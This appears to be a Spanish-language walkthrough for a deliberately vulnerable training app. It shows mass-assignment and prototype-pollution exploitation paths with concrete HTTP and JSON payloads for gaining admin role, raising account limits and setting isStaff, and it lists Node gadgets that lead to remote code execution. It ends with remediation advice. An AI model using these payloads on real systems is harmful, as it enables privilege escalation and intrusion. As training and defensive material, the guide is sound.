# 📝 Mass Assignment y Prototype Pollution

Mass assignment (API3 BOPLA, escritura): el backend copia **todas** las propiedades del body al modelo (`Object.assign(user, req.body)`, `Model.update(req.body)`, `@ModelAttribute`, `params.permit!`), incluidas las que el usuario no debería poder cambiar.

**Cómo descubrir propiedades ocultas:** mira las respuestas (GET `/api/v1/users/me` muestra `role`, `accountTier`, `dailyTransferLimit`, `kycStatus`, `isVerified`...), el JS, la documentación OpenAPI, otros endpoints (admin), y adivina (`isAdmin`, `role`, `verified`, `balance`, `status`). Param Miner (Burp) también sirve.

### <a id="ma-register-admin"></a>Registro con rol admin ★
<details><summary>🧭 Ruta de explotación</summary>

```http
POST /api/v1/auth/register
Content-Type: application/json

{"username":"eviladmin","password":"Evil12345!","fullName":"x","role":"admin","kycStatus":"VERIFIED","accountTier":"black"}
```
La respuesta trae `role: "admin"` y un token de admin + flag.

</details>

### <a id="ma-profile-tier"></a>Escalar tier y límite desde el perfil ★★
<details><summary>🧭 Ruta de explotación</summary>

1. **Mi perfil → Datos personales → Guardar**: `PATCH /api/v1/users/me {"fullName","phone","email"}`.
2. Agrega propiedades que viste en `GET /users/me`:
   ```json
   {"fullName":"Pentester","accountTier":"black","dailyTransferLimit":999999,"kycStatus":"VERIFIED"}
   ```

</details>

### <a id="ma-proto-pollution"></a>Prototype Pollution vía preferencias ★★★★
**Objetivo:** que `GET /api/v1/staff/dashboard` (exige `user.isStaff`) te deje entrar sin tener esa propiedad.

<details><summary>🧭 Ruta de explotación</summary>

1. `POST /api/v1/users/me/preferences` combina tu JSON con las preferencias actuales usando un `deepMerge` recursivo con `for...in`, sin filtrar claves.
2. `JSON.parse` crea `__proto__` como propiedad propia; al hacer `target["__proto__"]` el merge escribe en **Object.prototype**:
   ```json
   {"__proto__": {"isStaff": true}}
   ```
   (Envíalo como texto crudo en Repeater: si lo construyes con un literal JS, `__proto__` no se serializa.)
   Alternativa: `{"constructor": {"prototype": {"isStaff": true}}}`.
3. `GET /api/v1/staff/dashboard` → `polluted: true` + flag. **Todos** los objetos del proceso heredan `isStaff`.
4. Limpia con *Reset de datos* en el Scoreboard.
5. Gadgets reales de PP en Node: `shell`/`NODE_OPTIONS` en `child_process.spawn`, `outputFunctionName` en EJS, `sourceURL` en lodash.template, `escapeFunction`, `client` en Pug → RCE.

</details>

**Remediación:** DTOs con allowlist de campos editables; en JS, `Object.create(null)`, `Map`, bloquear `__proto__`/`constructor`/`prototype`, `Object.freeze(Object.prototype)` y `--disable-proto=delete`; librerías de merge seguras.
